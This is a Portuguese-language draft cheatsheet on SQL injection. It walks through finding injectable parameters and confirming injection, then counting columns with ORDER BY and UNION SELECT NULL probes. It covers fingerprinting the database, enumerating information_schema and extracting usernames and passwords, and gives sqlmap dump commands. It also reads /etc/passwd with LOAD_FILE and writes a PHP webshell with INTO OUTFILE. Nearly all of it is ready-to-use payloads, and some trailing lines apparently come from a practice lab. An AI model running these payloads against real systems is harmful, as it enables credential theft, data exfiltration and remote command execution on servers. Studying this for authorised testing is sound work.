---
tipo: cheatsheet
categoria:
ferramenta_tecnologia:
tags:
  - cheatsheet
criado:
  "{ date }":
atualizado:
  "{ date }":
status: rascunho
---
# SQL Injection — Fundamentos & UNION-based

## Contexto de Uso

> Pense: "Esse input vai parar dentro de uma query SQL sem ser tratado?" O objetivo é quebrar a sintaxe da query original e injetar a sua própria lógica/comando.

###### Exemplo Simples
```
`SELECT a, b FROM table1 UNION SELECT c, d FROM table2`
dois criterios:
- As consultas individuais devem retornar o mesmo número de colunas.
- Os tipos de dados em cada coluna devem ser compatíveis entre as consultas individuais.
- Quantas colunas estão sendo retornadas da consulta original.
- Quais colunas retornadas da consulta original são de um tipo de dados adequado para manter os resultados da consulta injetada.
```

##### existem dois métodos eficazes para determinar quantas colunas estão sendo retornadas da consulta original.
###### 1
Um método envolve a injeção de uma série de `ORDER BY`cláusulas e incrementando o índice de coluna especificado até que ocorra um erro. Por exemplo, se o ponto de injeção é uma cadeia de caracteres cotada dentro do `WHERE`cláusula da consulta original, você enviaria:

```
ORDER BY 1-- ' ORDER BY 2-- ' ORDER BY 3-- etc.
```
###### 2
O segundo método envolve a apresentação de uma série de `UNION SELECT`cargas úteis especificando um número diferente de valores nulos:
```
UNION SELECT NULL-- ' UNION SELECT NULL,NULL-- ' UNION SELECT NULL,NULL,NULL-- etc
```


###### Para o oracle
```
`' UNION SELECT NULL FROM DUAL--`
```

##### Depois de determinar o número de colunas necessárias, você pode sondar cada coluna para testar se ela pode conter dados de string
```
'UNION SELECT 'a',NULL,NULL,NULL-- 
'UNION SELECT NULL,'a',NULL,NULL--
'UNION SELECT NULL,NULL,'a',NULL-- 
'UNION SELECT NULL,NULL,NULL,'a'--`
```

Em alguns casos, a consulta no exemplo anterior pode retornar apenas uma única coluna.

Você pode recuperar vários valores juntos dentro desta única coluna, concatenando os valores juntos. Você pode incluir um separador para permitir que você distinga os valores combinados. Por exemplo, no Oracle você pode enviar a entrada:
`' UNION SELECT username || '~' || password FROM users--`


#### Listando conteudo de dados

A maioria dos tipos de banco de dados (exceto Oracle) tem um conjunto de visualizações chamado esquema de informações. Isso fornece informações sobre a base de dados.

Por exemplo, você pode consultar `information_schema.tables`para listar as tabelas no banco de dados:

```
SELECT * 
FROM information_schema.tables;
```

##### Exemplo de Retorno

|                   |                  |                |                |
| ----------------- | ---------------- | -------------- | -------------- |
| **TABLE_CATALOG** | **TABLE_SCHEMA** | **TABLE_NAME** | **TABLE_TYPE** |
| `MyDatabase`      | `dbo`            | `Products`     | BASE TABLE     |
| `MyDatabase`      | `dbo`            | `Users`        | BASE TABLE     |
| `MyDatabase`      | `dbo`            | `Feedback`     | BASE TABLE     |

> [!INFO] A saída acima indica que existem três tabelas base no banco de dados: **Products**, **Users** e **Feedback**.

##### 2. Listando Colunas de uma Tabela (`information_schema.columns`)
Para inspecionar as colunas e seus respectivos tipos de dados em uma tabela específica, filtre a view `columns` pelo nome da tabela:

```
SELECT * 
FROM information_schema.columns 
WHERE table_name = 'Users';
```

##### Exemplo de Retorno

|                   |                  |                |                 |               |
| ----------------- | ---------------- | -------------- | --------------- | ------------- |
| **TABLE_CATALOG** | **TABLE_SCHEMA** | **TABLE_NAME** | **COLUMN_NAME** | **DATA_TYPE** |
| `MyDatabase`      | `dbo`            | `Users`        | `UserId`        | `int`         |
| `MyDatabase`      | `dbo`            | `Users`        | `Username`      | `varchar`     |
| `MyDatabase`      | `dbo`            | `Users`        | `Password`      | `varchar`     |

> [!TIP] Essa consulta exibe todas as colunas declaradas na tabela `Users`, acompanhadas dos tipos de dados definidos no esquema.


#### Encontre:

```
?id=, ?user=, ?search=, ?category=, ?sort=, ?order=, ?filter=
Login (usuário/senha), busca, filtros de produto, paginação,
cookies, headers (User-Agent, X-Forwarded-For), campos de formulário
```

_Padrão clássico (vulnerável):_

```php
$query = "SELECT * FROM products WHERE id = '" . $_GET['id'] . "'";
```

#### Descubra a origem e entenda a construção

```
1. Exemplo de construção
SELECT * FROM users WHERE username = '$user' AND password = '$pass'

2. Origem
Query string, body de form, JSON, cookie, header

3. Compreenda o contexto da injeção
   - String (entre aspas simples/duplas) ou numérico (sem aspas)?
   - Dentro de WHERE, ORDER BY, LIMIT, INSERT, nome de coluna/tabela?
   - Qual SGBD? (MySQL, PostgreSQL, MSSQL, Oracle, SQLite — sintaxe muda tudo)
   - Erro aparece na tela (facilita) ou é silencioso (precisa de blind)?
```

---

## Passo 1 — Confirmar que existe injeção

```sql
' 
"
`
')
")
;
-- 
#
/*
OR 1=1
OR 1=1--
OR 1=1#
' OR '1'='1
' OR '1'='1'--
' OR '1'='1'#
" OR "1"="1
```

**Testes de causa/efeito (muito usados pra confirmar sem erro na tela):**

```sql
?id=1 AND 1=1    → deve retornar igual ao normal (verdadeiro)
?id=1 AND 1=2    → deve retornar vazio/diferente (falso)
?id=1'           → quebra a query, costuma dar erro 500 ou comportamento estranho
?id=1''          → "corrige" de volta (escapando a aspas), confirma injeção
```

---

## Passo 2 — Descobrir número de colunas (pré-requisito pro UNION)

```sql
' ORDER BY 1--
' ORDER BY 2--
' ORDER BY 3--
... (incrementa até dar erro) → nº de colunas = último que funcionou

# alternativa, mais rápido com muitas colunas
' ORDER BY 10--   (se der erro, tenta 5, depois 2 ou 7... busca binária)
```

```sql
' UNION SELECT NULL--
' UNION SELECT NULL,NULL--
' UNION SELECT NULL,NULL,NULL--
... (incrementa até não dar erro) → confirma nº de colunas
```

---

## Passo 3 — UNION-based: extrair dados de verdade

**Descobrir quais colunas aparecem na tela (refletem valor):**

```sql
' UNION SELECT 1,2,3--
' UNION SELECT 'a','b','c'--
```

_(veja na resposta qual número/letra aparece — é ali que você injeta os dados reais)_

**Descobrir o SGBD:**

```sql
' UNION SELECT @@version,2,3--          -- MySQL / MSSQL
' UNION SELECT version(),2,3--           -- PostgreSQL
' UNION SELECT * FROM v$version--    -- Oracle
' UNION SELECT sqlite_version(),2,3--     -- SQLite
```

**Enumerar bancos de dados (MySQL):**

```sql
' UNION SELECT schema_name,2,3 FROM information_schema.schemata--
```

**Enumerar tabelas do banco atual:**

```sql
' UNION SELECT table_name,2,3 FROM information_schema.tables WHERE table_schema=database()--
```

**Enumerar colunas de uma tabela:**

```sql
' UNION SELECT column_name,2,3 FROM information_schema.columns WHERE table_name='users'--
```

**Extrair os dados (o prêmio final):**

```sql
' UNION SELECT username,password,3 FROM users--
```

**Concatenar múltiplas colunas numa só (quando só tem 1 coluna refletida):**

```sql
-- MySQL
' UNION SELECT CONCAT(username,0x3a,password),2,3 FROM users--
-- PostgreSQL / genérico
' UNION SELECT username || ':' || password, 2, 3 FROM users--
```

---

## Dump automatizado — sqlmap (base, vai ser detalhado nos outros arquivos)

```bash
# teste rápido
sqlmap -u "http://alvo/produto?id=1" --batch

# com cookie de sessão
sqlmap -u "http://alvo/produto?id=1" --cookie="PHPSESSID=abc123" --batch

# listar bancos
sqlmap -u "http://alvo/produto?id=1" --dbs

# listar tabelas de um banco
sqlmap -u "http://alvo/produto?id=1" -D nome_do_banco --tables

# dump de uma tabela
sqlmap -u "http://alvo/produto?id=1" -D nome_do_banco -T users --dump
```

---

## Extras úteis

**Comentários por SGBD (pra fechar a query original):**

```sql
MySQL      → -- (precisa de espaço depois)  ou  #  ou  /*comentário*/
PostgreSQL → --
MSSQL      → --
Oracle     → --  (não usa #)
```

**Ler arquivo do servidor via SQLi (MySQL, se tiver privilégio FILE):**

```sql
' UNION SELECT LOAD_FILE('/etc/passwd'),2,3--
```

**Escrever webshell via SQLi (MySQL, INTO OUTFILE):**

```sql
' UNION SELECT '<?php system($_GET["cmd"]); ?>',2,3 INTO OUTFILE '/var/www/html/shell.php'--
```

---

## Tenho Acesso o que procurar??

- [[SQL Injection - Blind]]
- [[SQL Injection - Error-based e Bypass]]
- [[Linux - Locais Críticos]]

---

#cheatsheet #{{categoria}}

---





'+UNION+SELECT+column_name,+NULL+FROM+information_schema.columns+WHERE+table_name='users_gzhont'--

`'+UNION+SELECT+table_name,+NULL+FROM+information_schema.tables--`